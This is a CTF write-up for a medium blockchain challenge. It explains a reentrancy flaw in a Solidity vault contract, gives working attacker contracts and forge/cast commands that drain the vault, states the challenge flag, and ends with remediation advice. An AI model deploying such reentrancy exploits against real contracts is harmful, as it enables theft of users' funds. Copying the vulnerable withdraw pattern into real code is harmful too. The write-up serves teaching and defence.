# 💥 Challenge 3: Shattered Safe

| Field               | Value                                      |
| ------------------- | ------------------------------------------ |
| **Difficulty**      | 🟡 Medium                                  |
| **Category**        | Blockchain / Smart Contract                |
| **OWASP Reference** | SC08:2026 — Reentrancy Attacks             |
| **Points**          | 300                                        |
| **Flag**            | `COMPFEST18(r33ntr4ncy_th3_cl4ss1c_dr41n)` |

---

## 📋 Challenge Description

> _The ShatteredSafe is a decentralized vault holding 10 ETH of community funds. Users can deposit and withdraw freely. But something is dangerously wrong with the withdrawal mechanism..._
>
> _Can you drain the entire safe? You'll need more than a simple function call — you'll need to think like an attacker._
>
> _Author: Problem Setter Team_

Players are given a funded wallet (with some ETH for gas + attack capital) and access to a `ShatteredSafe` vault contract holding **10 ETH**. The goal is to drain the safe completely. Unlike the Easy challenges, this one requires **deploying a custom attacker contract**.

---

## 🔍 Source Code Analysis

### ShatteredSafe.sol

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract ShatteredSafe {
    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint256 balance = balances[msg.sender];
        require(balance > 0, "No balance");

        // BUG: External call BEFORE state update
        (bool success, ) = msg.sender.call{value: balance}("");
        require(success, "Transfer failed");

        // State updated AFTER external call - reentrancy!
        balances[msg.sender] = 0;
    }

    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
```

### Setup.sol

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./ShatteredSafe.sol";

contract Setup {
    ShatteredSafe public safe;

    constructor() payable {
        require(msg.value == 10 ether, "Must deploy with 10 ether");
        safe = new ShatteredSafe();
        safe.deposit{value: 10 ether}();
    }

    function isSolved() public view returns (bool) {
        return address(safe).balance == 0;
    }
}
```

---

## 🐛 Vulnerability Identification

**OWASP SC08:2026 — Reentrancy Attacks**

The `withdraw()` function violates the **Checks-Effects-Interactions (CEI)** pattern. It sends ETH to the caller **before** zeroing their balance.

### The Vulnerable Code Flow

```
withdraw() called by attacker:
    1. balance = balances[attacker]     → 1 ETH ✅ (Check)
    2. require(balance > 0)              → passes ✅ (Check)
    3. msg.sender.call{value: 1 ether}   → sends ETH ⚡ (Interaction FIRST!)
         ↓
    Attacker's receive() fires:
         → calls withdraw() AGAIN       → re-enters!
              1. balance = balances[attacker] → STILL 1 ETH (not updated!)
              2. require(balance > 0)         → passes!
              3. msg.sender.call{value: 1 ETH} → sends more ETH
                   ↓
              Attacker's receive() fires AGAIN:
                   → calls withdraw() AGAIN
                   ... (repeats until safe is drained)
         ↓
    4. balances[attacker] = 0            → finally updates (too late!)
```

The key insight is that **`balances[msg.sender] = 0`** (line 4) only executes **after** the entire reentrancy chain completes. During all recursive calls, `balances[attacker]` still shows the original deposit amount, so each withdrawal passes the `require` check.

### Visual Execution Flow

```
┌─────────────────────────────────────────────────────────┐
│                    ShatteredSafe                         │
│  Balance: 10 ETH    balances[attacker] = 1 ETH          │
│                                                         │
│  withdraw() {                                            │
│    balance = 1 ETH  ✅                                   │
│    require(1 > 0)   ✅                                   │
│    SEND 1 ETH ──────────────► Attacker.receive() {       │
│    ┊                          │  if safe.balance >= 1    │
│    ┊                          │    safe.withdraw() ──┐   │
│    ┊                          │  }                   │   │
│    ┊  ◄──────────────────────────────────────────────┘   │
│    ┊  withdraw() {                                       │
│    ┊    balance = 1 ETH  ✅  (NOT YET UPDATED!)          │
│    ┊    SEND 1 ETH ─────────► Attacker.receive() ...     │
│    ┊    ... (repeats 10x)                                │
│    ┊  }                                                  │
│    balances[attacker] = 0  (finally executes)            │
│  }                                                       │
└─────────────────────────────────────────────────────────┘
```

---

## 🎯 Step-by-Step Exploitation

### Step 1: Write the Attacker Contract

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./ShatteredSafe.sol";

contract Attacker {
    ShatteredSafe public target;
    address public owner;

    constructor(address _target) {
        target = ShatteredSafe(_target);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Need at least 1 ether");
        // Deposit into the safe — this gives us a legitimate balance
        target.deposit{value: msg.value}();
        // Trigger withdrawal — starts the reentrancy chain
        target.withdraw();
    }

    receive() external payable {
        // Each time the safe sends us ETH, we re-enter withdraw()
        // This continues until the safe is drained
        if (address(target).balance >= 1 ether) {
            target.withdraw();
        }
    }

    function collectLoot() external {
        require(msg.sender == owner, "Not owner");
        payable(owner).transfer(address(this).balance);
    }
}
```

### Step 2: Deploy the Attacker

Compile and deploy the `Attacker` contract, passing the `ShatteredSafe` address to the constructor.

### Step 3: Execute the Attack

Call `attack()` with 1 ETH. This deposits 1 ETH into the safe, then calls `withdraw()`. The `receive()` function triggers recursive re-entry:

- **Iteration 1**: Withdraw 1 ETH (safe: 10 ETH → 9 ETH)
- **Iteration 2**: Withdraw 1 ETH (safe: 9 ETH → 8 ETH)
- ...
- **Iteration 10**: Withdraw 1 ETH (safe: 1 ETH → 0 ETH)
- **Iteration 11**: `address(target).balance >= 1 ether` is false — recursion stops

### Step 4: Collect the loot

Call `collectLoot()` to send the stolen ETH back to the player wallet.

### Step 5: Verify

```bash
cast call $SETUP_ADDR "isSolved()" --rpc-url $RPC_URL
# Returns: true
```

---

## 💻 Exploit Contract (Exploit.sol)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./contracts/Setup.sol";

contract Exploit {
    ShatteredSafe public target;

    constructor(Setup setup) payable {
        require(msg.value >= 1 ether, "Send at least 1 ETH");

        // 1. Get the safe instance from Setup
        target = setup.safe();

        // 2. Deposit 1 ETH — gives us a legitimate balance entry
        target.deposit{value: 1 ether}();

        // 3. Trigger withdraw → starts the reentrancy chain via receive()
        target.withdraw();

        // 4. Forward all stolen ETH back to the player
        payable(msg.sender).transfer(address(this).balance);

        // 5. Verify the challenge is solved
        require(setup.isSolved(), "Exploit failed");
    }

    /**
     * @dev Fallback — triggered each time the safe sends ETH.
     *      Re-enters withdraw() while our balance is still recorded as 1 ETH.
     *
     *      Iteration 1: safe sends 1 ETH → receive() → withdraw() again
     *      Iteration 2: safe sends 1 ETH → receive() → withdraw() again
     *      ...
     *      Iteration 10: safe sends 1 ETH → receive() → safe balance < 1 → STOP
     */
    receive() external payable {
        if (address(target).balance >= 1 ether) {
            target.withdraw();
        }
    }
}
```

### Deploy & Run

```bash
# Deploy with 1 ETH — constructor auto-executes the full reentrancy drain
forge create Exploit.sol:Exploit \
  --rpc-url $RPC_URL \
  --private-key $PLAYER_KEY \
  --value 1ether \
  --broadcast \
  --constructor-args $SETUP_ADDR

# Verify
cast call $SETUP_ADDR "isSolved()" --rpc-url $RPC_URL
```

---

## 🛡️ Remediation

### 1. Follow the Checks-Effects-Interactions (CEI) Pattern

**Update state BEFORE making external calls:**

```solidity
function withdraw() public {
    uint256 balance = balances[msg.sender];
    require(balance > 0, "No balance");

    // Effect: update state FIRST
    balances[msg.sender] = 0;

    // Interaction: external call LAST
    (bool success, ) = msg.sender.call{value: balance}("");
    require(success, "Transfer failed");
}
```

### 2. Use a Reentrancy Guard (Mutex)

OpenZeppelin's `ReentrancyGuard` prevents a function from being called while it's still executing:

```solidity
import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

contract SecureSafe is ReentrancyGuard {
    function withdraw() public nonReentrant {
        uint256 balance = balances[msg.sender];
        require(balance > 0);
        balances[msg.sender] = 0;
        (bool success, ) = msg.sender.call{value: balance}("");
        require(success);
    }
}
```

### 3. Use `transfer()` or `send()` instead of `call()`

While `transfer()` and `send()` forward only 2,300 gas (preventing reentrancy), they are **not recommended** as gas costs can change. The CEI pattern + ReentrancyGuard is the preferred approach.

---

## 📚 References

- [OWASP SC08:2026 — Reentrancy Attacks](https://scs.owasp.org/sctop10/)
- [SWC-107: Reentrancy](https://swcregistry.io/docs/SWC-107)
- [The DAO Hack (2016)](https://www.gemini.com/cryptopedia/the-dao-hack-makerdao) — $60M stolen via reentrancy
- [Checks-Effects-Interactions Pattern](https://docs.soliditylang.org/en/latest/security-considerations.html#re-entrancy)
- [OpenZeppelin ReentrancyGuard](https://docs.openzeppelin.com/contracts/5.x/api/utils#ReentrancyGuard)
- [Damn Vulnerable DeFi — Side Entrance](https://www.damnvulnerabledefi.xyz/challenges/side-entrance/) — Similar CTF challenge
